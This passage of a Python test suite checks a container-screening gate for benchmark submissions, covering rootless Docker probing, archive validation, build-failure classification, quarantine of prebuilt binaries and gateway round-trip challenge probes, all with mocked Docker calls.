        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())
    assert result.outcome == ScreeningOutcome.DETERMINISTIC_REJECT
    assert "SCR-CONTRACT-004" in result.detail
    assert not any(call[0] in {"build", "buildx"} for call in calls)


async def test_rootless_executor_policy_fails_closed_before_download(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []

    async def rootful(args: list[str], **_: Any) -> tuple[int, str]:
        calls.append(args)
        if args[0] == "info":
            return 0, '["name=seccomp,profile=builtin","name=cgroupns"]'
        return 0, ""

    gate = _gate_with(
        make_config(require_rootless_docker=True), rootful, tarball=tarball
    )
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())
    assert result.outcome == ScreeningOutcome.RETRYABLE_INFRA
    assert result.evidence[-1].code == "executor-isolation-unavailable"
    assert calls[0] == ["info", "--format", "{{json .SecurityOptions}}"]
    assert not any(call[0] in {"build", "buildx", "run"} for call in calls)
    assert not any(call[:2] == ["network", "create"] for call in calls)


async def test_rootless_executor_policy_allows_build_and_caches_probe(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    run = _ok_run(calls)

    async def rootless(args: list[str], **kwargs: Any) -> tuple[int, str]:
        if args[0] == "info":
            calls.append(args)
            return 0, '["name=seccomp,profile=builtin","name=rootless"]'
        return await run(args, **kwargs)

    gate = _gate_with(
        make_config(require_rootless_docker=True), rootless, tarball=tarball
    )
    async with gate._client:
        first = await _screen(gate, hashlib.sha256(tarball).hexdigest())
        second = await _screen(gate, hashlib.sha256(tarball).hexdigest())
    assert first.passed and second.passed
    assert sum(call[0] == "info" for call in calls) == 1


async def test_rootless_executor_transient_unavailable_retries_and_succeeds(
    make_config: Callable[..., ScreenerConfig],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    sleeps: list[float] = []
    run = _ok_run(calls)
    info_attempts = 0

    async def fake_sleep(delay: float) -> None:
        sleeps.append(delay)

    monkeypatch.setattr("ditto_screener.gate.asyncio.sleep", fake_sleep)

    async def waking_rootless(args: list[str], **kwargs: Any) -> tuple[int, str]:
        nonlocal info_attempts
        if args[0] == "info":
            calls.append(args)
            info_attempts += 1
            if info_attempts == 1:
                return (
                    1,
                    'template: :1:7: executing "" at <.SecurityOptions>: '
                    "reflect: indirection through nil pointer to embedded "
                    "struct field Info",
                )
            if info_attempts == 2:
                return 0, ""
            return 0, '["name=seccomp,profile=builtin","name=rootless"]'
        return await run(args, **kwargs)

    gate = _gate_with(
        make_config(require_rootless_docker=True), waking_rootless, tarball=tarball
    )
    async with gate._client:
        first = await _screen(gate, hashlib.sha256(tarball).hexdigest())
        second = await _screen(gate, hashlib.sha256(tarball).hexdigest())
    assert first.passed and second.passed
    assert info_attempts == 3
    assert sleeps == [1.0, 2.0]


async def test_rootless_executor_persistent_unavailable_reaches_terminal_state(
    make_config: Callable[..., ScreenerConfig],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    sleeps: list[float] = []

    async def fake_sleep(delay: float) -> None:
        sleeps.append(delay)

    monkeypatch.setattr("ditto_screener.gate.asyncio.sleep", fake_sleep)

    async def down(args: list[str], **_: Any) -> tuple[int, str]:
        calls.append(args)
        if args[0] == "info":
            return 1, "Cannot connect to the Docker daemon"
        return 0, ""

    gate = _gate_with(make_config(require_rootless_docker=True), down, tarball=tarball)
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())
    assert result.outcome == ScreeningOutcome.RETRYABLE_INFRA
    assert result.evidence[-1].code == "executor-isolation-unavailable"
    assert "after 5 attempts" in result.detail
    assert "Cannot connect to the Docker daemon" in result.detail
    assert len(calls) == 5
    assert sleeps == [1.0, 2.0, 4.0, 8.0]
    assert not any(call[0] in {"build", "buildx", "run"} for call in calls)


async def test_rootless_executor_retry_stops_at_lease_margin(
    make_config: Callable[..., ScreenerConfig],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    sleeps: list[float] = []
    loop = asyncio.get_running_loop()
    tight_deadline = LeaseDeadline(loop.time() + 10.5)

    async def fake_sleep(delay: float) -> None:
        sleeps.append(delay)
        # Advance simulated time against the remaining lease budget.
        tight_deadline.expires_at -= delay

    monkeypatch.setattr("ditto_screener.gate.asyncio.sleep", fake_sleep)

    async def down(args: list[str], **_: Any) -> tuple[int, str]:
        calls.append(args)
        return 1, "daemon still starting"

    gate = _gate_with(make_config(require_rootless_docker=True), down, tarball=tarball)
    async with gate._client:
        result = await _screen(
            gate, hashlib.sha256(tarball).hexdigest(), deadline=tight_deadline
        )
    assert result.outcome == ScreeningOutcome.RETRYABLE_INFRA
    assert result.evidence[-1].code == "lease-budget-exhausted"
    assert len(calls) < 5
    assert sleeps[:2] == [1.0, 2.0]
    assert sleeps[-1] < 4.0


async def test_rootless_executor_pre_probe_lease_exhaustion_uses_operator_code(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []

    async def down(args: list[str], **_: Any) -> tuple[int, str]:
        calls.append(args)
        return 1, "daemon still starting"

    gate = _gate_with(make_config(require_rootless_docker=True), down, tarball=tarball)
    loop = asyncio.get_running_loop()
    expired_deadline = LeaseDeadline(loop.time() + 1.0)
    async with gate._client:
        result = await _screen(
            gate, hashlib.sha256(tarball).hexdigest(), deadline=expired_deadline
        )
    assert result.outcome == ScreeningOutcome.RETRYABLE_INFRA
    assert result.evidence[-1].code == "lease-budget-exhausted"
    assert calls == []


async def test_rootless_executor_unavailable_skips_preexecution_source_review(
    make_config: Callable[..., ScreenerConfig],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Executor isolation is verified before any paid pre-execution lead review."""
    tarball = _valid_tar()
    resolve_calls = 0

    async def rootful(args: list[str], **_: Any) -> tuple[int, str]:
        if args[0] == "info":
            return 0, '["name=seccomp,profile=builtin","name=cgroupns"]'
        return 0, ""

    async def fail_if_called(*_args: Any, **_kwargs: Any) -> Any:
        nonlocal resolve_calls
        resolve_calls += 1
        raise AssertionError("resolve_lead must not run when executor is unavailable")

    gate = _gate_with(
        make_config(require_rootless_docker=True), rootful, tarball=tarball
    )
    monkeypatch.setattr(gate._source_reviewer, "resolve_lead", fail_if_called)
    monkeypatch.setattr(
        "ditto_screener.gate.TarSourceRepository.malicious_preflight",
        lambda *_args, **_kwargs: SourceReviewObservation(
            outcome="suspicious",
            summary="static lead",
            categories=("prompt_injection",),
        ),
    )
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())
    assert result.outcome == ScreeningOutcome.RETRYABLE_INFRA
    assert result.evidence[-1].code == "executor-isolation-unavailable"
    assert resolve_calls == 0


@pytest.mark.parametrize(
    "files",
    [
        {
            "Dockerfile": (
                b"FROM python:3.12-alpine\nCOPY app.py /app.py\n"
                b'CMD ["python","/app.py"]\n'
            ),
            "app.py": b"print('python harness')\n",
            "requirements.txt": b"\n",
        },
        {
            "Dockerfile": (
                b'FROM node:22-alpine\nCOPY . /app\nCMD ["node","/app/server.js"]\n'
            ),
            "package.json": b'{"scripts":{"start":"node server.js"}}\n',
            "server.ts": b"console.log('typescript harness')\n",
            "server.js": b"console.log('javascript runtime')\n",
        },
        {
            "Dockerfile": (
                b"FROM golang:1.24-alpine\nCOPY . /src\n"
                b"RUN cd /src && go build -o /agent .\n"
                b'CMD ["/agent"]\n'
            ),
            "go.mod": b"module example/harness\n\ngo 1.24\n",
            "main.go": b"package main\nfunc main() {}\n",
        },
        {
            "Dockerfile": (
                b"FROM rust:1.88-alpine\nCOPY . /src\n"
                b"RUN cd /src && cargo build --release\n"
                b'CMD ["/src/target/release/agent"]\n'
            ),
            "Cargo.toml": b'[package]\nname="agent"\nversion="0.1.0"\n',
            "src/main.rs": b"fn main() {}\n",
        },
        {
            "Dockerfile": (
                b"FROM eclipse-temurin:21-jre\nCOPY agent.jar /agent.jar\n"
                b'CMD ["java","-jar","/agent.jar"]\n'
            ),
            "agent.jar": b"opaque fixture",
        },
    ],
    ids=["python", "typescript", "go", "rust", "other-language"],
)
async def test_container_contract_is_language_neutral(
    make_config: Callable[..., ScreenerConfig], files: dict[str, bytes]
) -> None:
    tarball = _make_tar(files)
    calls: list[list[str]] = []
    gate = _gate_with(make_config(), _ok_run(calls), tarball=tarball)

    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.PASS
    build = next(call for call in calls if call[:2] == ["buildx", "build"])
    assert build[build.index("--memory") + 1] == "8g"
    assert build[build.index("--memory-swap") + 1] == "8g"


@pytest.mark.parametrize("alias", ["src/./main.rs", "src//main.rs"])
async def test_container_contract_rejects_noncanonical_member_alias(
    make_config: Callable[..., ScreenerConfig], alias: str
) -> None:
    tarball = _valid_tar(**{alias: b"fn replacement() {}\n"})
    calls: list[list[str]] = []
    gate = _gate_with(make_config(), _ok_run(calls), tarball=tarball)

    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.DETERMINISTIC_REJECT
    assert "non-canonical path" in result.detail
    assert not any(call[0] in {"build", "buildx"} for call in calls)


async def test_container_contract_rejects_member_flood_before_build(
    make_config: Callable[..., ScreenerConfig], monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr("ditto_screener.gate._MAX_ARCHIVE_MEMBERS", 3)
    monkeypatch.setattr(
        tarfile.TarFile,
        "getmembers",
        lambda _self: pytest.fail("member cap must stream archive headers"),
    )
    tarball = _valid_tar(**{"empty-directory": b""})
    calls: list[list[str]] = []
    gate = _gate_with(make_config(), _ok_run(calls), tarball=tarball)

    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert _MAX_ARCHIVE_MEMBERS == 20_000
    assert result.outcome == ScreeningOutcome.DETERMINISTIC_REJECT
    assert "too many members" in result.detail
    assert not any(call[0] in {"build", "buildx"} for call in calls)


async def test_prebuilt_binary_entrypoint_is_advisory_quarantine(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    """The provenance heuristic reviews, never rejects.

    Text matching cannot prove the image skips the crate build (a wrapper
    build script is legitimate; ``RUN echo cargo`` is not a build), so the
    prebuilt-looking Dockerfile still builds and health-checks, then routes
    to operator-reviewed quarantine with the advisory evidence attached.
    """
    tarball = _valid_tar(
        Dockerfile=(
            b"FROM debian:bookworm-slim\n"
            b"COPY agent /usr/local/bin/agent\n"
            b'ENTRYPOINT ["/usr/local/bin/agent"]\n'
        )
    )
    calls: list[list[str]] = []
    gate = _gate_with(make_config(), _ok_run(calls), tarball=tarball)
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())
    assert result.outcome == ScreeningOutcome.QUARANTINE
    assert not result.submits_verdict
    assert any(
        item.code == "image-binding-heuristic" and item.module_id == "stable-core"
        for item in result.evidence
    )
    assert any(call[:2] == ["buildx", "build"] for call in calls)


def test_image_binding_escalation_preserves_review_and_policy_identity() -> None:
    adjudication = {
        "decision": "clear",
        "reason": "review completed",
        "model": "openai/gpt-5.6-sol",
        "prompt_revision": "adjudicator-v3-policy-v12",
        "notes_considered": 1,
        "policy_version": 12,
    }
    notes = (
        {
            "kind": "cleared",
            "category": "general_runtime",
            "summary": "Reviewed the served runtime path.",
            "stage": "l3",
        },
    )
    decision = ScreeningDecision(
        outcome=ScreeningOutcome.PASS,
        detail="",
        manifest_digest="ab" * 32,
        evidence=(
            PolicyEvidence(
                "source-review", "source-review-adjudicated", "review completed"
            ),
        ),
        adjudication=adjudication,
        review_notes=notes,
        policy_version=12,
    )

    escalated = gate_module._with_image_binding_advisory(
        decision, "prebuilt entrypoint requires provenance review"
    )

    assert escalated.outcome == ScreeningOutcome.QUARANTINE
    assert escalated.policy_version == 12
    assert escalated.adjudication == adjudication
    assert escalated.review_notes == notes
    assert escalated.reason_code == "image-binding-heuristic"


def test_image_binding_advisory_preserves_an_existing_quarantine_reason() -> None:
    decision = core_decision(
        ScreeningOutcome.QUARANTINE,
        code="source-finding-held",
        summary="source finding requires operator review",
        detail="private policy quarantine pending operator review",
    )
    result = gate_module._with_image_binding_advisory(
        decision, "prebuilt entrypoint requires provenance review"
    )
    assert result.reason_code == "source-finding-held"
    assert result.evidence[-1].code == "image-binding-heuristic"


@pytest.mark.parametrize(
    "outcome",
    [
        ScreeningOutcome.PASS,
        ScreeningOutcome.PASS_INCONCLUSIVE,
        ScreeningOutcome.QUARANTINE,
    ],
)
@pytest.mark.parametrize("record_count", [1, 16])
def test_image_binding_advisory_preserves_the_deciding_reason_and_record(
    outcome: ScreeningOutcome, record_count: int
) -> None:
    reason = "source-review-step-budget-exhausted"
    deciding = PolicyEvidence("source-review", reason, "source review exhausted")
    decision = ScreeningDecision(
        outcome=outcome,
        detail="",
        manifest_digest="ab" * 32,
        reason_code=reason,
        review_audit={"stage": "l1", "reason_code": reason},
        evidence=(
            *(
                PolicyEvidence("prior-audit", f"prior-{i}", "earlier observation")
                for i in range(record_count - 1)
            ),
            deciding,
        ),
    )
    result = gate_module._with_image_binding_advisory(decision, "image needs review")
    assert result.outcome == ScreeningOutcome.QUARANTINE
    assert result.reason_code == reason
    assert result.review_audit == decision.review_audit
    assert deciding in result.evidence
    assert result.evidence[-1].code == "image-binding-heuristic"
    assert len(result.evidence) == min(record_count + 1, 16)
    assert decision.outcome == outcome
    assert decision.evidence[-1] == deciding


async def test_build_only_skips_image_binding_advisory_and_passes(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    """The same prebuilt-entrypoint artifact that routes a FULL screen to an
    advisory QUARANTINE must PASS on a build-only pass. The image-binding
    advisory can only escalate to QUARANTINE, which the worker rejects for a
    build_only item — keeping it would fail submission and loop with no verdict.
    The submission's anti-cheat review is already adjudicated; build-only just
    (re)builds the image.
    """
    tarball = _valid_tar(
        Dockerfile=(
            b"FROM debian:bookworm-slim\n"
            b"COPY agent /usr/local/bin/agent\n"
            b'ENTRYPOINT ["/usr/local/bin/agent"]\n'
        )
    )
    calls: list[list[str]] = []
    gate = _gate_with(make_config(), _ok_run(calls), tarball=tarball)
    async with gate._client:
        result = await _screen(
            gate, hashlib.sha256(tarball).hexdigest(), build_only=True
        )
    assert result.outcome == ScreeningOutcome.PASS
    assert result.submits_verdict
    # It still builds the image (that is the whole point of a build-only pass).
    assert any(call[:2] == ["buildx", "build"] for call in calls)


async def test_screen_decision_binds_the_claimed_policy_version(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    gate = _gate_with(make_config(), _ok_run(), tarball=tarball)

    async with gate._client:
        result = await _screen(
            gate,
            hashlib.sha256(tarball).hexdigest(),
            build_only=True,
            policy_version=12,
        )

    assert result.outcome == ScreeningOutcome.PASS
    assert result.policy_version == 12


async def test_build_and_health_failures_are_deterministic(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()

    async def build_failure(
        args: list[str], *, stdin: Any = None, **_: Any
    ) -> tuple[int, str]:
        if args[:2] == ["buildx", "build"]:
            if stdin is not None:
                stdin.read()
            return 1, "error[E0432]: unresolved import"
        return 0, ""

    gate = _gate_with(make_config(), build_failure, tarball=tarball)
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())
    assert result.outcome == ScreeningOutcome.DETERMINISTIC_REJECT
    assert "unresolved import" in result.detail

    async def unhealthy(
        args: list[str], *, stdin: Any = None, **_: Any
    ) -> tuple[int, str]:
        if args[:2] == ["buildx", "build"] and stdin is not None:
            stdin.read()
            _write_iidfile(args)
        if args[:4] == ["image", "inspect", "--format", "{{.Id}}"]:
            return 0, "sha256:" + "34" * 32
        if args[0] == "exec" and any("http://harness:" in arg for arg in args):
            return 1, "HTTP 503"
        return 0, ""

    gate = _gate_with(make_config(run_timeout_seconds=0.05), unhealthy, tarball=tarball)
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())
    assert result.outcome == ScreeningOutcome.DETERMINISTIC_REJECT
    assert "never healthy" in result.detail


async def test_exited_harness_fails_health_immediately_with_retained_logs(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    """An exited ``--rm`` harness used to burn the full health deadline.

    Keep the stopped container until the gate's normal teardown, so the first
    failed sidecar probe can inspect the lifecycle state and attach its bounded
    logs to the verdict.
    """

    tarball = _valid_tar()
    calls: list[list[str]] = []
    harness_name = (
        "ditto-screen-550e8400-e29b-41d4-a716-446655440000-"
        "7c5df3f9-3ea7-47ba-92d1-1bbcf4c5f300"
    )

    async def exited_harness(
        args: list[str], *, stdin: Any = None, **_: Any
    ) -> tuple[int, str]:
        calls.append(args)
        if args[:2] == ["buildx", "build"] and stdin is not None:
            stdin.read()
            _write_iidfile(args)
        if args[:4] == ["image", "inspect", "--format", "{{.Id}}"]:
            return 0, "sha256:" + "34" * 32
        if args[0] == "exec" and any("http://harness:" in arg for arg in args):
            return 1, "<urlopen error [Errno -3] Try again>"
        if args[:4] == ["container", "inspect", "--format", "{{.State.Status}}"]:
            return 0, "exited"
        if args[:2] == ["logs", harness_name]:
            return 0, "application exited: missing runtime dependency"
        return 0, ""

    gate = _gate_with(
        make_config(run_timeout_seconds=60.0), exited_harness, tarball=tarball
    )
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.DETERMINISTIC_REJECT
    assert "harness exited before its health endpoint became ready" in result.detail
    assert "missing runtime dependency" in result.detail
    assert not any(
        call[0] == "run" and call[-1] == "sha256:" + "34" * 32 and "--rm" in call
        for call in calls
    )


async def test_image_declared_volume_is_rejected_before_runtime(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []

    async def declared_volume(
        args: list[str], *, stdin: Any = None, **_: Any
    ) -> tuple[int, str]:
        calls.append(args)
        if args[:2] == ["buildx", "build"] and stdin is not None:
            stdin.read()
            _write_iidfile(args)
        if args[:4] == ["image", "inspect", "--format", "{{.Id}}"]:
            return 0, "sha256:" + "34" * 32
        if args[:3] == ["image", "inspect", "--format"]:
            return 0, "declared"
        return 0, ""

    gate = _gate_with(make_config(), declared_volume, tarball=tarball)
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())
    assert result.outcome == ScreeningOutcome.DETERMINISTIC_REJECT
    assert "declares writable volumes" in result.detail
    assert not any(call[0] == "run" for call in calls)


async def test_expired_lease_budget_short_circuits_before_download(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    gate = _gate_with(make_config(), _ok_run(calls), tarball=tarball)
    loop = asyncio.get_running_loop()
    async with gate._client:
        # A deadline already in the past: the gate must abandon the screen as
        # retryable-infra without building (no docker calls at all).
        result = await gate.screen(
            agent_id=_AGENT,
            attempt_id=_ATTEMPT,
            bench_version=12,
            miner_hotkey=_MINER,
            sha256=hashlib.sha256(tarball).hexdigest(),
            download_url=_URL,
            deadline=loop.time() - 1.0,
        )
    assert result.outcome == ScreeningOutcome.RETRYABLE_INFRA
    assert "lease budget exhausted" in result.detail
    assert not any(args and args[0] in {"build", "buildx"} for args in calls)


async def test_gateway_start_failure_is_retryable_infrastructure(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()

    async def no_daemon(
        args: list[str], *, stdin: Any = None, **_: Any
    ) -> tuple[int, str]:
        if args[:2] == ["buildx", "build"] and stdin is not None:
            stdin.read()
            _write_iidfile(args)
        if args[:4] == ["image", "inspect", "--format", "{{.Id}}"]:
            return 0, "sha256:" + "34" * 32
        if args[:2] == ["network", "create"]:
            return 1, "Cannot connect to the Docker daemon"
        return 0, ""

    gate = _gate_with(make_config(), no_daemon, tarball=tarball)
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())
    assert result.outcome == ScreeningOutcome.RETRYABLE_INFRA
    assert result.detail.startswith("screener error:")


async def test_gateway_certificate_failure_is_retryable_infrastructure(
    make_config: Callable[..., ScreenerConfig], monkeypatch: pytest.MonkeyPatch
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []

    def cert_timeout(_state_dir: str) -> None:
        raise gate_module.subprocess.TimeoutExpired("openssl", 15)

    monkeypatch.setattr(gate_module, "_write_openrouter_shim_certs", cert_timeout)
    gate = _gate_with(make_config(), _ok_run(calls), tarball=tarball)
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.RETRYABLE_INFRA
    assert "openrouter shim certs unavailable" in result.detail
    assert not any(args[:2] == ["network", "create"] for args in calls)


async def test_docker_daemon_build_failure_is_retryable_infrastructure(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()

    async def no_daemon(
        args: list[str], *, stdin: Any = None, **_: Any
    ) -> tuple[int, str]:
        if args[:2] == ["buildx", "build"]:
            if stdin is not None:
                stdin.read()
            return 1, "Cannot connect to the Docker daemon"
        return 0, ""

    gate = _gate_with(make_config(), no_daemon, tarball=tarball)
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())
    assert result.outcome == ScreeningOutcome.RETRYABLE_INFRA
    assert result.detail.startswith("screener error:")


@pytest.mark.parametrize(
    "failure",
    [
        "no space left on device",
        "failed to solve: failed to mount buildkit snapshot",
        "TLS handshake timeout fetching registry layer",
        "secret gh_token: not found",
        "process was killed: out of memory",
        "process didn't exit successfully: rustc (signal: 9, SIGKILL: kill)",
        "executor failed running [/bin/sh -c build]: exit code: 137",
        "container state: OOMKilled=true",
        # Build aborted by a deploy / `systemctl restart docker` under the
        # worker: BuildKit reports a cancellation, which must requeue, not
        # terminally reject the miner's crate.
        "ERROR: failed to build: failed to solve: Canceled: context canceled",
    ],
)
async def test_transient_build_failures_are_retryable_infrastructure(
    make_config: Callable[..., ScreenerConfig], failure: str
) -> None:
    tarball = _valid_tar()

    async def transient_failure(
        args: list[str], *, stdin: Any = None, **_: Any
    ) -> tuple[int, str]:
        if args[:2] == ["buildx", "build"]:
            if stdin is not None:
                stdin.read()
            return 1, failure
        return 0, ""

    gate = _gate_with(make_config(), transient_failure, tarball=tarball)
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())
    assert result.outcome == ScreeningOutcome.RETRYABLE_INFRA
    assert result.detail.startswith("screener error:")


@pytest.mark.parametrize("exit_code", [-15, 137, 143])
async def test_signal_interrupted_build_is_retryable_infrastructure(
    make_config: Callable[..., ScreenerConfig],
    exit_code: int,
) -> None:
    tarball = _valid_tar()

    async def interrupted(
        args: list[str], *, stdin: Any = None, **_: Any
    ) -> tuple[int, str]:
        if args[:2] == ["buildx", "build"]:
            if stdin is not None:
                stdin.read()
            return exit_code, "step 3/9"
        return 0, ""

    gate = _gate_with(make_config(), interrupted, tarball=tarball)
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())
    assert result.outcome == ScreeningOutcome.RETRYABLE_INFRA
    expected_signal = "SIGTERM" if exit_code < 0 else f"({exit_code})"
    assert expected_signal in result.detail


async def test_failure_diagnostics_are_bounded(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    gate = _gate_with(make_config(), _ok_run(), tarball=_valid_tar())

    async def logs(args: list[str], **_: Any) -> tuple[int, str]:
        if args == ["logs", "harness"]:
            return 0, "harness error body"
        if args == ["logs", "gateway"]:
            return 0, "gateway request log"
        return 0, ""

    gate._run = logs  # type: ignore[method-assign]
    detail = await gate._with_container_logs(
        "health failed",
        harness_container="harness",
        gateway_container="gateway",
    )
    await gate._client.aclose()
    assert "harness error body" in detail
    assert "gateway request log" in detail


async def test_private_challenge_observes_isolated_gateway_dataflow(
    make_config: Callable[..., ScreenerConfig], tmp_path: Path
) -> None:
    gate = _gate_with(make_config(), _ok_run(), tarball=_valid_tar())
    state = tmp_path / "gateway-calls"
    token = "ephemeral-audit-output"

    async def request(*_: Any, **__: Any) -> tuple[int, str]:
        state.write_text("1\n")
        return 0, '{"final_text":"prefix ephemeral-audit-output suffix"}'

    gate._request_from_sidecar = request  # type: ignore[method-assign]
    observation = await gate._run_private_challenge(
        "rotating-control",
        {"case_id": "private-control"},
        5,
        harness_base="http://harness:8080",
        probe_container="probe",
        gateway_response_token=token,
        gateway_state_file=str(state),
    )
    await gate._client.aclose()

    assert observation.ok
    assert observation.gateway_calls == 1
    assert observation.gateway_token_observed
    assert observation.json_keys == ("final_text",)


async def test_private_challenge_keeps_http_body_out_of_failure_code(
    make_config: Callable[..., ScreenerConfig], tmp_path: Path
) -> None:
    gate = _gate_with(make_config(), _ok_run(), tarball=_valid_tar())
    state = tmp_path / "gateway-calls"

    async def rejected(*_: Any, **__: Any) -> tuple[int, str]:
        return 22, "HTTP 422: request body echoed-private-challenge-token"

    gate._request_from_sidecar = rejected  # type: ignore[method-assign]
    observation = await gate._run_private_challenge(
        "v8-behavioral-oracle",
        {"case_id": "private-control"},
        5,
        harness_base="http://harness:8080",
        probe_container="probe",
        gateway_response_token="nonce-token",
        gateway_state_file=str(state),
    )
    await gate._client.aclose()

    assert not observation.ok
    assert observation.error_code == "challenge-http-422"
    assert "echoed-private-challenge-token" not in observation.error_code


async def test_private_challenge_classifies_transport_failures_without_traceback(
    make_config: Callable[..., ScreenerConfig], tmp_path: Path
) -> None:
    gate = _gate_with(make_config(), _ok_run(), tarball=_valid_tar())
    state = tmp_path / "gateway-calls"

    async def rejected(*_: Any, **__: Any) -> tuple[int, str]:
        return 24, "transport request failed"

    gate._request_from_sidecar = rejected  # type: ignore[method-assign]
    observation = await gate._run_private_challenge(
        "v8-behavioral-oracle",
        {"case_id": "private-control"},
        5,
        harness_base="http://harness:8080",
        probe_container="probe",
        gateway_response_token="nonce-token",
        gateway_state_file=str(state),
    )
    await gate._client.aclose()

    assert not observation.ok
    assert observation.error_code == "challenge-transport-failure"


async def test_private_challenge_scores_the_gateway_encoded_oracle(
    make_config: Callable[..., ScreenerConfig], tmp_path: Path
) -> None:
    """A harness that surfaces the second-turn answer clears the objective oracle."""
    gate = _gate_with(make_config(), _ok_run(), tarball=_valid_tar())
    state = tmp_path / "gateway-calls"

    async def two_turn(*_: Any, **__: Any) -> tuple[int, str]:
        state.write_text("1\n1\n")  # two observed gateway round-trips
        return 0, '{"final_text":"the model returned oracle-answer-token"}'

    gate._request_from_sidecar = two_turn  # type: ignore[method-assign]
    observation = await gate._run_private_challenge(
        "v8-behavioral-oracle",
        {"protocol": "gateway_round_trip"},
        5,
        harness_base="http://harness:8080",
        probe_container="probe",
        gateway_response_token="nonce-token",
        oracle_answer="oracle-answer-token",
        gateway_state_file=str(state),
    )
    await gate._client.aclose()

    assert observation.ok
    assert observation.gateway_calls == 2
    assert observation.oracle_answer_correct


async def test_private_challenge_flags_wrong_oracle_answer(
    make_config: Callable[..., ScreenerConfig], tmp_path: Path
) -> None:
    """A table that never makes the round-trip cannot surface the answer token."""
    gate = _gate_with(make_config(), _ok_run(), tarball=_valid_tar())
    state = tmp_path / "gateway-calls"

    async def table(*_: Any, **__: Any) -> tuple[int, str]:
        return 0, '{"final_text":"static precomputed answer"}'

    gate._request_from_sidecar = table  # type: ignore[method-assign]
    observation = await gate._run_private_challenge(
        "v8-behavioral-oracle",
        {"protocol": "gateway_round_trip"},
        5,
        harness_base="http://harness:8080",
        probe_container="probe",
        gateway_response_token="nonce-token",
        oracle_answer="oracle-answer-token",
        gateway_state_file=str(state),
    )
    await gate._client.aclose()

    assert observation.ok
    assert observation.gateway_calls == 0
    assert not observation.oracle_answer_correct


async def test_private_challenge_restarts_zero_call_primary_once(
    make_config: Callable[..., ScreenerConfig], tmp_path: Path
) -> None:
    gate = _gate_with(make_config(), _ok_run(), tarball=_valid_tar())
    state = tmp_path / "gateway-calls"
    state.write_text("")
    attempts = 0
    restarts = 0

    async def challenge(*_: Any, **__: Any) -> gate_module.ChallengeObservation:
        nonlocal attempts
        attempts += 1
        return gate_module.ChallengeObservation(
            challenge_id="v8-behavioral-oracle",
            ok=attempts == 2,
            response_digest=None,
            elapsed_ms=5,
            error_code=None if attempts == 2 else "challenge-http-failure",
            gateway_calls=1 if attempts == 2 else 0,
        )

    async def restart(*_: Any, **__: Any) -> gate_module._StageResult:
        nonlocal restarts
        restarts += 1
        return gate_module._StageResult(True, "")

    gate._run_private_challenge = challenge  # type: ignore[method-assign]
    gate._restart_harness_for_compatibility = restart  # type: ignore[method-assign]
    primary = gate_module._AuditRuntime(
        harness_base="http://harness:8080",
        gateway_response_token="nonce",
        oracle_answer="answer",
        gateway_state_file=str(state),
    )

    observation, runtime = await gate._run_private_challenge_with_compatibility(
        "v8-behavioral-oracle",
        {"case_id": "c", "tools": [{"name": "search_memories"}]},
        5,
        audit_runtime=primary,
        tag="sha256:" + "34" * 32,
        container="harness",
        gateway_container="gateway",
        network="network",
        gateway_state_dir=str(tmp_path),
    )
    await gate._client.aclose()

    assert observation.ok
    assert observation.gateway_calls == 1
    assert runtime.provider == "chutes"
    assert attempts == 2
    assert restarts == 1


@pytest.mark.parametrize("gateway_calls", [0, 1])
async def test_private_challenge_keeps_a_usable_primary_observation(
    make_config: Callable[..., ScreenerConfig],
    tmp_path: Path,
    gateway_calls: int,
) -> None:
    gate = _gate_with(make_config(), _ok_run(), tarball=_valid_tar())
    state = tmp_path / "gateway-calls"
    state.write_text("1\n" * gateway_calls)

    async def challenge(*_: Any, **__: Any) -> gate_module.ChallengeObservation:
        return gate_module.ChallengeObservation(
            challenge_id="v8-behavioral-oracle",
            ok=True,
            response_digest="ab" * 32,
            elapsed_ms=5,
            gateway_calls=gateway_calls,
        )

